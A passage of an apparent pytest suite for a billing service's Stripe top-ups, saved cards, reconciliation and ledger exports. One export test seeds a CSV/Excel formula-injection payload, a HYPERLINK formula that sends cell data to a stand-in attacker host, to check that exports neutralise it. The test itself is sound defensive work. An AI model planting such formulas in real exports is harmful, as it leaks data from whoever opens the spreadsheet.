        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990052")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="processing"))
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 502
        assert "still being processed" in res.json()["detail"]
        history = await client.get("/api/v1/users/me/billing/topups", headers=headers)
        items = history.json()["items"]
        assert [t["status"] for t in items] == [TopupStatus.pending]
        assert items[0]["stripe_payment_intent_id"] == "pi_endpoint_test"

    async def test_an_earlier_unconfirmed_topup_is_settled_before_charging_again(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        """The owner comes back after "we could not confirm this payment" and
        pays again. Stripe did take the first payment, so it is credited now and
        the card is left alone."""
        from src.core.billing_constants import TOPUP_IN_FLIGHT_SECONDS

        await self._owner(db, test_user, "9990053")
        earlier = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=TOPUP_IN_FLIGHT_SECONDS + 30,
            amount_cents=7000,
            stripe_payment_intent_id="pi_earlier",
        )
        fake = _EndpointStripe(
            stripe_record={
                "id": "pi_earlier",
                "status": "succeeded",
                "amount": 7000,
                "metadata": {"topup_id": str(earlier.id)},
                "error": None,
            }
        )
        _patch_stripe(monkeypatch, fake)
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 409
        assert "earlier top-up has now been confirmed" in res.json()["detail"]
        assert fake.intents == []  # no second charge
        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        assert balance.json()["balance_cents"] == 7000

    async def test_no_new_charge_while_an_earlier_one_cannot_be_checked(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        from src.core.billing_constants import TOPUP_IN_FLIGHT_SECONDS

        await self._owner(db, test_user, "9990054")
        await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=TOPUP_IN_FLIGHT_SECONDS + 30,
            amount_cents=7000,
            stripe_payment_intent_id="pi_earlier",
        )
        fake = _EndpointStripe(lookup_error=stripe.APIConnectionError("timed out"))
        _patch_stripe(monkeypatch, fake)

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={"amount_cents": 5000, "payment_method_id": "pm_card"},
        )

        assert res.status_code == 503
        assert fake.intents == []

    async def test_save_card_sets_default_payment_method(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990041")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="succeeded"))
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={
                "amount_cents": 5000,
                "payment_method_id": "pm_new",
                "save_card": True,
            },
        )
        assert res.status_code == 201

        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        body = balance.json()
        assert body["has_payment_method"] is True
        assert body["default_payment_method_id"] == "pm_new"

    async def test_requires_action_returns_402_and_no_credit(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        # 3-D Secure isn't completed server-side, so a non-succeeded intent fails.
        await self._owner(db, test_user, "9990042")
        _patch_stripe(monkeypatch, _EndpointStripe(intent_status="requires_action"))
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_3ds"},
        )
        assert res.status_code == 402

        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        assert balance.json()["balance_cents"] == 0

        history = await client.get("/api/v1/users/me/billing/topups", headers=headers)
        items = history.json()["items"]
        assert len(items) == 1
        assert items[0]["status"] == TopupStatus.failed

    async def test_card_declined_returns_402(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        await self._owner(db, test_user, "9990043")
        _patch_stripe(
            monkeypatch,
            _EndpointStripe(
                charge_error=stripe.CardError(
                    "Your card was declined.", param="number", code="card_declined"
                )
            ),
        )
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.post(
            "/api/v1/users/me/billing/topup",
            headers=headers,
            json={"amount_cents": 5000, "payment_method_id": "pm_bad"},
        )
        assert res.status_code == 402

        balance = await client.get("/api/v1/users/me/billing/balance", headers=headers)
        assert balance.json()["balance_cents"] == 0


class TestPaymentMethods:
    async def test_list_returns_saved_cards(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        carrier = await _make_carrier(db, usdot="9990050")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.default_payment_method_id = "pm_1"
        await account.save(db)

        _patch_stripe(
            monkeypatch,
            _EndpointStripe(
                methods=[
                    {
                        "id": "pm_1",
                        "brand": "visa",
                        "last4": "4242",
                        "exp_month": 12,
                        "exp_year": 2030,
                    },
                    {
                        "id": "pm_2",
                        "brand": "mastercard",
                        "last4": "4444",
                        "exp_month": 1,
                        "exp_year": 2031,
                    },
                ]
            ),
        )

        res = await client.get(
            "/api/v1/users/me/billing/payment-methods",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        cards = res.json()
        assert {c["id"] for c in cards} == {"pm_1", "pm_2"}
        default = next(c for c in cards if c["id"] == "pm_1")
        assert default["is_default"] is True

    async def test_delete_unknown_card_returns_404(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        carrier = await _make_carrier(db, usdot="9990051")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        await account.save(db)

        _patch_stripe(monkeypatch, _EndpointStripe(methods=[]))

        res = await client.delete(
            "/api/v1/users/me/billing/payment-methods/pm_nope",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 404

    async def test_removing_the_auto_topup_card_turns_auto_topup_off(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        """ENG-1135: a detached card cannot be charged, but auto top-up kept
        reading as on and active with that card."""
        carrier = await _make_carrier(db, usdot="9990052")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.default_payment_method_id = "pm_other"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_auto"
        await account.save(db)
        fake = _EndpointStripe(methods=[{"id": "pm_auto"}, {"id": "pm_other"}])
        _patch_stripe(monkeypatch, fake)
        headers = {"Authorization": f"Bearer {test_token}"}

        res = await client.delete(
            "/api/v1/users/me/billing/payment-methods/pm_auto", headers=headers
        )

        assert res.status_code == 204
        assert fake.detached == ["pm_auto"]
        config = (
            await client.get("/api/v1/users/me/billing/auto-topup", headers=headers)
        ).json()
        assert config["enabled"] is False
        assert config["is_active"] is False
        assert config["payment_method_id"] is None
        assert "was removed" in config["last_error"]
        # The other card, and its place as the default, are untouched.
        await db.refresh(account)
        assert account.default_payment_method_id == "pm_other"

    async def test_removing_another_card_leaves_auto_topup_alone(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        carrier = await _make_carrier(db, usdot="9990053")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        account.auto_topup_enabled = True
        account.auto_topup_threshold_cents = 2000
        account.auto_topup_amount_cents = 10000
        account.auto_topup_payment_method_id = "pm_auto"
        await account.save(db)
        _patch_stripe(
            monkeypatch,
            _EndpointStripe(methods=[{"id": "pm_auto"}, {"id": "pm_other"}]),
        )

        res = await client.delete(
            "/api/v1/users/me/billing/payment-methods/pm_other",
            headers={"Authorization": f"Bearer {test_token}"},
        )

        assert res.status_code == 204
        await db.refresh(account)
        assert account.auto_topup_enabled is True
        assert account.auto_topup_payment_method_id == "pm_auto"
        assert account.auto_topup_last_error is None


class TestReceipt:
    async def test_receipt_missing_topup_returns_404(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token
    ):
        carrier = await _make_carrier(db, usdot="9990060")
        await give_carrier_access(db, test_user, carrier)

        res = await client.get(
            "/api/v1/users/me/billing/topups/999999/receipt",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 404

    async def test_receipt_for_unsucceeded_topup_returns_409(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token
    ):
        carrier = await _make_carrier(db, usdot="9990061")
        await give_carrier_access(db, test_user, carrier)
        topup = Topup(
            user_id=test_user.id,
            amount_cents=5000,
            status=TopupStatus.pending,
        )
        await topup.save(db)

        res = await client.get(
            f"/api/v1/users/me/billing/topups/{topup.id}/receipt",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 409


class TestFinalizeTopupIdempotency:
    async def test_double_finalize_credits_once(self, db: AsyncSession, test_user):
        from src.services import billing_service

        topup = Topup(
            user_id=test_user.id,
            amount_cents=7000,
            status=TopupStatus.pending,
            stripe_payment_intent_id="pi_idem",
            created_by=test_user.id,
        )
        await topup.save(db)

        first = await billing_service.finalize_topup_succeeded(db, "pi_idem")
        second = await billing_service.finalize_topup_succeeded(db, "pi_idem")
        assert first is not None and second is not None
        assert first.status == TopupStatus.succeeded

        # Credited exactly once despite two confirmations.
        account = await balance_service.get_account(db, test_user.id)
        assert account.balance_cents == 7000

    async def test_finalize_unknown_intent_returns_none(
        self, db: AsyncSession, test_user
    ):
        from src.services import billing_service

        result = await billing_service.finalize_topup_succeeded(db, "pi_unknown")
        assert result is None


class TestReconcilePendingTopups:
    """ENG-1122: a top-up whose request ended without an answer is settled
    from what Stripe recorded — credited if it was charged, failed if not."""

    async def _account(self, db, user, usdot):
        carrier = await _make_carrier(db, usdot=usdot)
        await give_carrier_access(db, user, carrier)
        account = await balance_service.get_or_create_account(db, user)
        account.stripe_customer_id = "cus_reconcile"
        await account.save(db)
        return account

    def _stripe(self, monkeypatch, **kwargs) -> _EndpointStripe:
        from src.services import billing_service

        fake = _EndpointStripe(**kwargs)
        monkeypatch.setattr(billing_service, "get_stripe_service", lambda: fake)
        return fake

    @staticmethod
    def _record(topup: Topup, status: str, *, amount=None, error=None) -> dict:
        return {
            "id": topup.stripe_payment_intent_id or f"pi_found_{topup.id}",
            "status": status,
            "amount": topup.amount_cents if amount is None else amount,
            "metadata": {"topup_id": str(topup.id)},
            "error": error,
        }

    async def test_charged_at_stripe_is_credited(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990060")
        topup = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=600,
            amount_cents=7000,
            stripe_payment_intent_id="pi_charged",
        )
        fake = self._stripe(monkeypatch, stripe_record=self._record(topup, "succeeded"))

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts == {"settled": 1, "failed": 0, "waiting": 0, "error": 0}
        assert fake.lookups == [("get", "pi_charged")]
        await db.refresh(topup)
        assert topup.status == TopupStatus.succeeded
        account = await balance_service.get_account(db, test_user.id)
        assert account.balance_cents == 7000

        # A second sweep finds nothing left to do and credits nothing.
        again = await billing_service.reconcile_pending_topups(db)
        assert again["settled"] == 0
        await db.refresh(account)
        assert account.balance_cents == 7000

    async def test_charge_is_found_by_its_metadata_when_the_id_was_never_saved(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990061")
        topup = await _stale_pending_topup(
            db, test_user.id, age_seconds=600, amount_cents=7000
        )
        fake = self._stripe(monkeypatch, stripe_record=self._record(topup, "succeeded"))

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts["settled"] == 1
        assert fake.lookups == [("find", "cus_reconcile", topup.id)]
        await db.refresh(topup)
        assert topup.status == TopupStatus.succeeded
        assert topup.stripe_payment_intent_id == f"pi_found_{topup.id}"
        account = await balance_service.get_account(db, test_user.id)
        assert account.balance_cents == 7000

    async def test_no_charge_at_stripe_is_given_time_then_failed(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.core.billing_constants import TOPUP_UNCONFIRMED_GIVE_UP_SECONDS
        from src.services import billing_service

        await self._account(db, test_user, "9990062")
        recent = await _stale_pending_topup(
            db, test_user.id, age_seconds=600, amount_cents=7000
        )
        old = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=TOPUP_UNCONFIRMED_GIVE_UP_SECONDS + 60,
            amount_cents=8000,
        )
        self._stripe(monkeypatch, stripe_record=None)

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts == {"settled": 0, "failed": 1, "waiting": 1, "error": 0}
        await db.refresh(recent)
        await db.refresh(old)
        assert recent.status == TopupStatus.pending
        assert old.status == TopupStatus.failed
        assert old.failure_reason == "The payment was not completed."
        account = await balance_service.get_account(db, test_user.id)
        assert account.balance_cents == 0

    async def test_declined_auto_topup_shows_stripes_reason_on_the_card(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990063")
        topup = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=600,
            amount_cents=7000,
            stripe_payment_intent_id="pi_declined",
            is_auto=True,
        )
        self._stripe(
            monkeypatch,
            stripe_record=self._record(
                topup, "requires_payment_method", error="Your card was declined."
            ),
        )

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts["failed"] == 1
        await db.refresh(topup)
        assert topup.status == TopupStatus.failed
        assert topup.failure_reason == "Your card was declined."
        account = await balance_service.get_account(db, test_user.id)
        assert account.auto_topup_last_error == "Your card was declined."
        assert account.balance_cents == 0

    async def test_a_different_amount_at_stripe_is_not_credited(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990064")
        topup = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=600,
            amount_cents=7000,
            stripe_payment_intent_id="pi_other_amount",
        )
        self._stripe(
            monkeypatch, stripe_record=self._record(topup, "succeeded", amount=70_000)
        )

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts["settled"] == 0 and counts["waiting"] == 1
        await db.refresh(topup)
        assert topup.status == TopupStatus.pending

    async def test_a_topup_still_in_flight_is_left_alone(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990065")
        await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=5,
            amount_cents=7000,
            stripe_payment_intent_id="pi_in_flight",
        )
        fake = self._stripe(monkeypatch, stripe_record=None)

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts == {"settled": 0, "failed": 0, "waiting": 0, "error": 0}
        assert fake.lookups == []

    async def test_one_owner_only_when_asked(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990066")
        other = await _make_user(db, "other-owner-reconcile@example.com")
        mine = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=600,
            amount_cents=7000,
            stripe_payment_intent_id="pi_mine",
        )
        theirs = await _stale_pending_topup(
            db,
            other.id,
            age_seconds=600,
            amount_cents=9000,
            stripe_payment_intent_id="pi_theirs",
        )
        fake = self._stripe(monkeypatch, stripe_record=self._record(mine, "succeeded"))

        counts = await billing_service.reconcile_pending_topups(
            db, user_id=test_user.id
        )

        assert counts["settled"] == 1
        assert fake.lookups == [("get", "pi_mine")]
        await db.refresh(theirs)
        assert theirs.status == TopupStatus.pending

    async def test_a_stripe_error_is_counted_and_the_topup_stays_pending(
        self, db: AsyncSession, test_user, monkeypatch
    ):
        from src.services import billing_service

        await self._account(db, test_user, "9990067")
        topup = await _stale_pending_topup(
            db,
            test_user.id,
            age_seconds=600,
            amount_cents=7000,
            stripe_payment_intent_id="pi_unreachable",
        )
        self._stripe(monkeypatch, lookup_error=stripe.APIConnectionError("timed out"))

        counts = await billing_service.reconcile_pending_topups(db)

        assert counts == {"settled": 0, "failed": 0, "waiting": 0, "error": 1}
        await db.refresh(topup)
        assert topup.status == TopupStatus.pending


class TestAutoTopupCardValidation:
    """PUT /auto-topup verifies the chosen card is still a saved method."""

    async def test_enable_with_unsaved_card_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        carrier = await _make_carrier(db, usdot="9990070")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        await account.save(db)

        # The customer has no saved cards, so the chosen pm can't be charged.
        _patch_stripe(monkeypatch, _EndpointStripe(methods=[]))

        res = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={
                "enabled": True,
                "threshold_cents": 2000,
                "amount_cents": 10000,
                "payment_method_id": "pm_gone",
            },
        )
        assert res.status_code == 422

    async def test_enable_with_saved_card_activates(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token, monkeypatch
    ):
        carrier = await _make_carrier(db, usdot="9990071")
        await give_carrier_access(db, test_user, carrier)
        account = await balance_service.get_or_create_account(db, test_user)
        account.stripe_customer_id = "cus_test"
        await account.save(db)

        _patch_stripe(
            monkeypatch,
            _EndpointStripe(
                methods=[{"id": "pm_ok", "brand": "visa", "last4": "4242"}]
            ),
        )

        res = await client.put(
            "/api/v1/users/me/billing/auto-topup",
            headers={"Authorization": f"Bearer {test_token}"},
            json={
                "enabled": True,
                "threshold_cents": 2000,
                "amount_cents": 10000,
                "payment_method_id": "pm_ok",
            },
        )
        assert res.status_code == 200
        body = res.json()
        assert body["enabled"] is True
        assert body["is_active"] is True
        assert body["payment_method_id"] == "pm_ok"


class TestHistoryPeriodFilter:
    """``start``/``end`` narrow the top-up + ledger lists to one period."""

    async def _seed(self, db: AsyncSession, test_user, carrier_id: int) -> None:
        for day, amount in ((1, 5000), (20, 7000)):
            topup = Topup(
                user_id=test_user.id,
                amount_cents=amount,
                status=TopupStatus.succeeded,
            )
            await topup.save(db)
            # created_at is set by the mixin; move it into the target month.
            topup.created_at = datetime(2026, 6, day, 12, 0, tzinfo=UTC)
            await topup.save(db)

            entry = await balance_service.credit(
                db,
                test_user.id,
                amount,
                entry_type=LedgerEntryType.topup,
                description=f"Top-up {day}",
                carrier_id=carrier_id,
            )
            entry.created_at = datetime(2026, 6, day, 12, 0, tzinfo=UTC)
            await entry.save(db)

    async def test_period_narrows_both_histories(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990101")
        await give_carrier_access(db, test_user, carrier)
        await self._seed(db, test_user, carrier.id)
        headers = {"Authorization": f"Bearer {test_token}"}
        window = {"start": "2026-06-10", "end": "2026-06-30"}

        topups = await client.get(
            "/api/v1/users/me/billing/topups", headers=headers, params=window
        )
        assert topups.status_code == 200
        assert [t["amount_cents"] for t in topups.json()["items"]] == [7000]

        ledger = await client.get(
            "/api/v1/users/me/billing/ledger", headers=headers, params=window
        )
        assert ledger.status_code == 200
        assert [e["amount_cents"] for e in ledger.json()["items"]] == [7000]

    async def test_no_period_returns_everything(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990102")
        await give_carrier_access(db, test_user, carrier)
        await self._seed(db, test_user, carrier.id)

        res = await client.get(
            "/api/v1/users/me/billing/topups",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 200
        assert res.json()["total"] == 2


class TestHistoryExports:
    """The export endpoints render the filtered period in each format."""

    async def _seed_ledger(self, db: AsyncSession, test_user, carrier_id: int) -> None:
        await balance_service.credit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.topup,
            description="Balance top-up",
            carrier_id=carrier_id,
        )
        await balance_service.debit(
            db,
            test_user.id,
            1895,
            entry_type=LedgerEntryType.mvr,
            description="MVR screening",
            carrier_id=carrier_id,
        )

    async def test_ledger_csv_contains_rows(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990103")
        await give_carrier_access(db, test_user, carrier)
        await self._seed_ledger(db, test_user, carrier.id)

        res = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"format": "csv"},
        )
        assert res.status_code == 200
        assert res.headers["content-type"].startswith("text/csv")
        assert "attachment; filename=" in res.headers["content-disposition"]
        body = res.content.decode("utf-8-sig")
        assert "Date,Type,Carrier,Description,Amount,Balance" in body
        assert "MVR screening" in body
        assert "-18.95" in body

    async def test_ledger_xlsx_and_pdf_render(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990104")
        await give_carrier_access(db, test_user, carrier)
        await self._seed_ledger(db, test_user, carrier.id)
        headers = {"Authorization": f"Bearer {test_token}"}

        xlsx = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers=headers,
            params={"format": "xlsx"},
        )
        assert xlsx.status_code == 200
        assert xlsx.content[:2] == b"PK"  # zip container = xlsx

        pdf = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers=headers,
            params={"format": "pdf"},
        )
        assert pdf.status_code == 200
        assert pdf.content[:5] == b"%PDF-"

    async def test_topup_export_honors_the_period(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990105")
        await give_carrier_access(db, test_user, carrier)
        for day, amount in ((1, 5000), (20, 7000)):
            topup = Topup(
                user_id=test_user.id,
                amount_cents=amount,
                status=TopupStatus.succeeded,
            )
            await topup.save(db)
            topup.created_at = datetime(2026, 6, day, 12, 0, tzinfo=UTC)
            await topup.save(db)

        res = await client.get(
            "/api/v1/users/me/billing/topups/export",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"format": "csv", "start": "2026-06-10", "end": "2026-06-30"},
        )
        assert res.status_code == 200
        body = res.content.decode("utf-8-sig")
        assert "70.00" in body
        assert "50.00" not in body

    async def test_export_rejects_an_unknown_format(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990106")
        await give_carrier_access(db, test_user, carrier)
        res = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"format": "docx"},
        )
        assert res.status_code == 422

    async def test_export_requires_a_billing_manager(
        self, client: AsyncClient, test_token: str
    ):
        res = await client.get(
            "/api/v1/users/me/billing/topups/export",
            headers={"Authorization": f"Bearer {test_token}"},
        )
        assert res.status_code == 403

    async def test_end_date_covers_the_whole_day(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        """An inclusive end date must not cut its own last day off at midnight."""
        carrier = await _make_carrier(db, usdot="9990107")
        await give_carrier_access(db, test_user, carrier)
        topup = Topup(
            user_id=test_user.id, amount_cents=4200, status=TopupStatus.succeeded
        )
        await topup.save(db)
        topup.created_at = datetime(2026, 6, 30, 18, 30, tzinfo=UTC)
        await topup.save(db)

        res = await client.get(
            "/api/v1/users/me/billing/topups/export",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"format": "csv", "start": "2026-06-01", "end": "2026-06-30"},
        )
        assert res.status_code == 200
        assert "42.00" in res.content.decode("utf-8-sig")

    async def test_inverted_period_is_rejected(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        carrier = await _make_carrier(db, usdot="9990108")
        await give_carrier_access(db, test_user, carrier)
        res = await client.get(
            "/api/v1/users/me/billing/ledger",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"start": "2026-06-30", "end": "2026-06-01"},
        )
        assert res.status_code == 422

    async def test_text_cells_cannot_smuggle_a_formula(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        """A driver name reaches the ledger description — it must not run in Excel."""
        carrier = await _make_carrier(db, usdot="9990109")
        await give_carrier_access(db, test_user, carrier)
        await balance_service.debit(
            db,
            test_user.id,
            1895,
            entry_type=LedgerEntryType.mvr,
            description='=HYPERLINK("https://evil.example/"&A2,"Open")',
            carrier_id=carrier.id,
        )
        headers = {"Authorization": f"Bearer {test_token}"}

        csv_res = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers=headers,
            params={"format": "csv"},
        )
        assert csv_res.status_code == 200
        assert "'=HYPERLINK" in csv_res.content.decode("utf-8-sig")

        xlsx_res = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers=headers,
            params={"format": "xlsx"},
        )
        assert xlsx_res.status_code == 200
        sheet = load_workbook(BytesIO(xlsx_res.content)).active
        description = sheet.cell(row=2, column=4)  # Date, Type, Carrier, Description
        assert description.data_type == "s"  # text — "f" would be a live formula
        assert description.value.startswith("'=")

    async def test_blank_text_cell_stays_blank(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        """Neutralization must not stamp an apostrophe onto an empty cell."""
        carrier = await _make_carrier(db, usdot="9990110")
        await give_carrier_access(db, test_user, carrier)
        # No carrier_id, so the Carrier column renders as "".
        await balance_service.credit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.topup,
            description="Balance top-up",
        )

        res = await client.get(
            "/api/v1/users/me/billing/ledger/export",
            headers={"Authorization": f"Bearer {test_token}"},
            params={"format": "csv"},
        )
        assert res.status_code == 200
        body = res.content.decode("utf-8-sig")
        assert ",,Balance top-up," in body
        assert "'" not in body

    async def test_spreadsheet_over_the_cap_is_refused(
        self,
        client: AsyncClient,
        db: AsyncSession,
        test_user,
        test_token: str,
        monkeypatch,
    ):
        """A spreadsheet is never silently truncated — it 413s instead."""
        monkeypatch.setattr("src.api.v1.endpoints.billing._EXPORT_MAX_ROWS", 1)
        carrier = await _make_carrier(db, usdot="9990111")
        await give_carrier_access(db, test_user, carrier)
        await self._seed_ledger(db, test_user, carrier.id)
        headers = {"Authorization": f"Bearer {test_token}"}

        for export_format in ("csv", "xlsx"):
            res = await client.get(
                "/api/v1/users/me/billing/ledger/export",
                headers=headers,
                params={"format": export_format},
            )
            assert res.status_code == 413, export_format
            assert "Narrow the period" in res.json()["detail"]

        # The PDF is a document, not a data dump: it still renders, truncated,
        # with a note on the page saying so.
        monkeypatch.setattr("src.services.billing_export.PDF_MAX_ROWS", 1)
        html = await _statement_html(
            client, test_token, monkeypatch, params={"format": "pdf"}
        )
        assert "Truncated to the first 1 rows" in html

    async def test_statement_totals_describe_the_period(
        self,
        client: AsyncClient,
        db: AsyncSession,
        test_user,
        test_token: str,
        monkeypatch,
    ):
        """Closing balance/charges/credits are the period's, not today's."""
        carrier = await _make_carrier(db, usdot="9990112")
        await give_carrier_access(db, test_user, carrier)
        for amount, day in ((10_000, 10), (-2_000, 12), (50_000, 25)):
            if amount > 0:
                entry = await balance_service.credit(
                    db,
                    test_user.id,
                    amount,
                    entry_type=LedgerEntryType.topup,
                    description="Balance top-up",
                    carrier_id=carrier.id,
                )
            else:
                entry = await balance_service.debit(
                    db,
                    test_user.id,
                    -amount,
                    entry_type=LedgerEntryType.mvr,
                    description="MVR screening",
                    carrier_id=carrier.id,
                )
            entry.created_at = datetime(2026, 6, day, 12, 0, tzinfo=UTC)
            await entry.save(db)

        html = await _statement_html(
            client,
            test_token,
            monkeypatch,
            params={"format": "pdf", "start": "2026-06-01", "end": "2026-06-20"},
        )
        # Jun 25's $500 top-up is outside the window: it moves no figure here, and
        # the closing balance is Jun 12's $80 — not the $580 the account holds now.
        assert _meta_value(html, "Entries") == "2"
        assert _meta_value(html, "Charges") == "$20.00"
        assert _meta_value(html, "Credits") == "$100.00"
        assert _meta_value(html, "Closing balance") == "$80.00"

    async def test_export_does_not_create_a_billing_account(
        self, client: AsyncClient, db: AsyncSession, test_user, test_token: str
    ):
        """A download is a read: it must not insert billing state (or call Stripe)."""
        carrier = await _make_carrier(db, usdot="9990113")
        await give_carrier_access(db, test_user, carrier)
        assert await balance_service.get_account(db, test_user.id) is None

        for path in ("topups", "ledger"):
            for export_format in ("csv", "pdf"):
                res = await client.get(
                    f"/api/v1/users/me/billing/{path}/export",
                    headers={"Authorization": f"Bearer {test_token}"},
                    params={"format": export_format},
                )
                assert res.status_code == 200, (path, export_format)

        assert await balance_service.get_account(db, test_user.id) is None

    async def test_statement_sizes_every_cell_including_the_blank_ones(
        self,
        client: AsyncClient,
        db: AsyncSession,
        test_user,
        test_token: str,
        monkeypatch,
    ):
        """Every statement cell carries an explicit width (ENG-765).

        xhtml2pdf sizes a column from its cells' explicit widths and, for a cell
        with no content at all, falls back to that cell's padding — so a single
        blank Carrier (a top-up belongs to the account, not a carrier) used to
        collapse the whole Carrier column to ~4pt and print it on top of
        Description.  The blank cell is the one that must be checked.
        """
        carrier = await _make_carrier(db, usdot="9990114")
        await give_carrier_access(db, test_user, carrier)
        await self._seed_ledger(db, test_user, carrier.id)
        # No carrier_id: this entry's Carrier cell renders empty.
        await balance_service.credit(
            db,
            test_user.id,
            5000,
            entry_type=LedgerEntryType.topup,
            description="Balance top-up FM-000021",
        )

        html = await _statement_html(
            client, test_token, monkeypatch, params={"format": "pdf"}
        )
        items = html.split('<table class="items">', 1)[1].split("</table>", 1)[0]
        cells = re.findall(r"<(t[hd])\b([^>]*)>", items)
        assert cells, "statement rendered no table cells"
        for tag, attrs in cells:
            assert "width='" in attrs, f"<{tag}{attrs}> has no width"

        headers = re.findall(r"<th[^>]*width='([\d.]+)%'", items)
        assert len(headers) == 6
        assert sum(float(width) for width in headers) == pytest.approx(100)

